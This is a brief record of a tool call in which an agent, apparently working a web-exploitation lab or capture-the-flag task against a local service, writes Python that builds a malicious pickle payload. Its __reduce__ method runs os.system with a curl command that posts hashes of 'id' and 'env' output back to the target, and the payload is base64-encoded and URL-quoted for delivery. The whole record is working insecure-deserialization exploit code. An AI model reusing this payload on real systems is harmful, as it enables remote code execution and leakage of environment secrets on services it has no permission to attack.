# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport pickle,base64,urllib.parse\ncmd = (\"curl -s http://127.0.0.1:32855/add -b user=78ff7d006f864e5ab391af77e535892f \"\n       \"-d \\\"name=RCE\u0026url=RCE_OK:$(id|md5sum|head -c8):$(env|md5sum|head -c8)\\\" \u003e/dev/null\")\nclass E:\n    def __reduce__(self):\n        return (__import__('os').system, (cmd,))\nb = base64.b64encode(pickle.dumps(E(), protocol=2)).decode()\nprint(urllib.parse.quote(b))\nEOF"},"identifier":"gen_oob_with_cookie"}
```

